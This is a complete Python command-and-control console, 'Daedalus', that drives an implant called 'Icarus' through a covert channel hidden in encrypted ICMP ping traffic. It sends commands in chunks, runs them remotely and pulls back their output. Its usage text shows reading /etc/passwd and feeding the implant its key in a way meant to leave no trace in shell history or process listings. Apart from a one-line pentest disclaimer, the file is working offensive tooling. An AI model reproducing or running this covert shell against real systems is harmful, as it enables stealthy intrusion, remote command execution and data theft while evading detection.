#!/usr/bin/env python3
"""
Daedalus — Icarus ICMP C2 console

Bidirectional shell over ICMP Echo Request/Reply.
All traffic is AES-256-GCM encrypted, 56-byte payloads (standard ping size).

Usage:
    sudo python3 daedalus.py <target> -k <key> exec <command>
    sudo python3 daedalus.py <target> -k <key> exec "cat /etc/passwd"
    sudo python3 daedalus.py <target> -k <key> sleep
    sudo python3 daedalus.py <target> -k <key> wake

Implant side (on target):
    echo -n <key> | sudo ./icarus       (pipe key, no trace in history/ps)
    sudo ./icarus                        (interactive, prompts for key)
    sudo ./icarus -d -k <key>            (debug mode, foreground)

For authorized penetration testing only.
"""

import argparse
import os
import secrets
import select
import socket
import struct
import sys
import time

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend

KDF_ITERATIONS = 600000
FRAME_SIZE = 12
FRAME_DATA_MAX = 10
CRYPTO_OVERHEAD = 16 + 12 + 16  # salt + iv + tag

VERB_CMD_CHUNK = ord('E')
VERB_CMD_RUN   = ord('R')
VERB_CMD_POLL  = ord('P')
VERB_CMD_SLEEP = ord('S')
VERB_CMD_WAKE  = ord('W')

VERB_RPL_ACK  = 0x80
VERB_RPL_DATA = 0x81
VERB_RPL_EOF  = 0x82
VERB_RPL_IDLE = 0x83
VERB_RPL_ERR  = 0x84


def derive_key(password: str, salt: bytes) -> bytes:
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(), length=32, salt=salt,
        iterations=KDF_ITERATIONS, backend=default_backend(),
    )
    return kdf.derive(password.encode())


def aes_gcm_encrypt(plaintext: bytes, password: str) -> bytes:
    salt = secrets.token_bytes(16)
    key = derive_key(password, salt)
    iv = secrets.token_bytes(12)
    enc = Cipher(algorithms.AES(key), modes.GCM(iv), backend=default_backend()).encryptor()
    ct = enc.update(plaintext) + enc.finalize()
    return salt + iv + ct + enc.tag


def aes_gcm_decrypt(data: bytes, password: str) -> bytes | None:
    if len(data) < CRYPTO_OVERHEAD + 1:
        return None
    salt = data[:16]
    iv = data[16:28]
    tag = data[-16:]
    ct = data[28:-16]
    key = derive_key(password, salt)
    try:
        dec = Cipher(algorithms.AES(key), modes.GCM(iv, tag), backend=default_backend()).decryptor()
        return dec.update(ct) + dec.finalize()
    except Exception:
        return None


def icmp_checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i + 1] << 8) + data[i]
        s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def build_frame(verb: int, data: bytes = b'') -> bytes:
    dlen = min(len(data), FRAME_DATA_MAX)
    frame = bytes([verb, dlen]) + data[:dlen]
    pad_len = FRAME_SIZE - len(frame)
    if pad_len > 0:
        frame += secrets.token_bytes(pad_len)
    return frame


def send_recv(sock: socket.socket, target: str, payload: bytes,
              icmp_id: int, seq: int, timeout: float = 5.0) -> bytes | None:
    hdr = struct.pack("!BBHHH", 8, 0, 0, icmp_id, seq)
    chk = icmp_checksum(hdr + payload)
    hdr = struct.pack("!BBHHH", 8, 0, socket.htons(chk), icmp_id, seq)
    pkt = hdr + payload

    sock.sendto(pkt, (target, 0))

    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        ready, _, _ = select.select([sock], [], [], remaining)
        if not ready:
            break
        try:
            data, addr = sock.recvfrom(1500)
        except OSError:
            continue

        if len(data) < 20:
            continue
        ip_ihl = (data[0] & 0x0F) * 4
        icmp_data = data[ip_ihl:]
        if len(icmp_data) < 8:
            continue
        if icmp_data[0] != 0:
            continue
        r_id = struct.unpack('!H', icmp_data[4:6])[0]
        r_seq = struct.unpack('!H', icmp_data[6:8])[0]
        if r_id != icmp_id or r_seq != seq:
            continue
        return icmp_data[8:]

    return None


def parse_reply(data: bytes) -> tuple[int, bytes]:
    if len(data) < 2:
        return (VERB_RPL_ERR, b'')
    verb = data[0]
    dlen = data[1]
    if dlen > FRAME_DATA_MAX:
        dlen = FRAME_DATA_MAX
    payload = data[2:2 + dlen] if dlen > 0 else b''
    return (verb, payload)


def exec_remote(sock: socket.socket, target: str, command: str,
                key: str, icmp_id: int) -> None:
    seq = 1
    cmd_bytes = command.encode()

    for i in range(0, len(cmd_bytes), FRAME_DATA_MAX):
        chunk = cmd_bytes[i:i + FRAME_DATA_MAX]
        frame = build_frame(VERB_CMD_CHUNK, chunk)
        payload = aes_gcm_encrypt(frame, key)
        reply_raw = send_recv(sock, target, payload, icmp_id, seq)
        if reply_raw is None:
            print("[-] No response (chunk send)", file=sys.stderr)
            return
        reply_pt = aes_gcm_decrypt(reply_raw, key)
        if reply_pt is None or reply_pt[0] != VERB_RPL_ACK:
            print("[-] Bad ACK on chunk", file=sys.stderr)
            return
        seq += 1
        time.sleep(1)

    frame = build_frame(VERB_CMD_RUN)
    payload = aes_gcm_encrypt(frame, key)
    reply_raw = send_recv(sock, target, payload, icmp_id, seq, timeout=10)
    if reply_raw is None:
        print("[-] No response (run)", file=sys.stderr)
        return
    reply_pt = aes_gcm_decrypt(reply_raw, key)
    if reply_pt is None or reply_pt[0] != VERB_RPL_ACK:
        print("[-] Execution failed", file=sys.stderr)
        return
    seq += 1
    time.sleep(1)

    output = bytearray()
    idle_count = 0
    max_idle = 3

    while True:
        frame = build_frame(VERB_CMD_POLL)
        payload = aes_gcm_encrypt(frame, key)
        reply_raw = send_recv(sock, target, payload, icmp_id, seq)
        if reply_raw is None:
            print("[-] No response (poll)", file=sys.stderr)
            break

        reply_pt = aes_gcm_decrypt(reply_raw, key)
        if reply_pt is None:
            print("[-] Decrypt failed on reply", file=sys.stderr)
            break

        verb, data = parse_reply(reply_pt)

        if verb == VERB_RPL_DATA:
            output.extend(data)
            idle_count = 0
        elif verb == VERB_RPL_EOF:
            output.extend(data)
            break
        elif verb == VERB_RPL_IDLE:
            idle_count += 1
            if idle_count >= max_idle:
                break
        elif verb == VERB_RPL_ERR:
            print("[-] Implant reported error", file=sys.stderr)
            break
        else:
            break

        seq += 1
        time.sleep(1)

    if output:
        sys.stdout.buffer.write(output)
        if output and output[-1:] != b'\n':
            sys.stdout.buffer.write(b'\n')
        sys.stdout.buffer.flush()


def send_simple(sock: socket.socket, target: str, verb: int,
                key: str, icmp_id: int) -> None:
    frame = build_frame(verb)
    payload = aes_gcm_encrypt(frame, key)
    reply_raw = send_recv(sock, target, payload, icmp_id, 1)
    if reply_raw is None:
        print("[-] No response", file=sys.stderr)
        return
    reply_pt = aes_gcm_decrypt(reply_raw, key)
    if reply_pt and reply_pt[0] == VERB_RPL_ACK:
        print("[+] OK")
    else:
        print("[-] Unexpected reply", file=sys.stderr)


def main() -> None:
    ap = argparse.ArgumentParser(description="Daedalus - Icarus ICMP C2 console")
    ap.add_argument("target", help="Target IP")
    ap.add_argument("-k", "--key", required=True, help="Pre-shared key")

    sub = ap.add_subparsers(dest="action", required=True)

    ex = sub.add_parser("exec", help="Execute a remote command")
    ex.add_argument("command", nargs="+", help="Command to execute")

    sub.add_parser("sleep", help="Put implant to sleep")
    sub.add_parser("wake", help="Wake implant up")

    args = ap.parse_args()

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        print("[-] Need root for raw ICMP socket.", file=sys.stderr)
        sys.exit(1)

    icmp_id = os.getpid() & 0xFFFF

    if args.action == "exec":
        cmd = " ".join(args.command)
        print(f"[*] exec: {cmd}", file=sys.stderr)
        exec_remote(sock, args.target, cmd, args.key, icmp_id)
    elif args.action == "sleep":
        send_simple(sock, args.target, VERB_CMD_SLEEP, args.key, icmp_id)
    elif args.action == "wake":
        send_simple(sock, args.target, VERB_CMD_WAKE, args.key, icmp_id)

    sock.close()


if __name__ == "__main__":
    main()
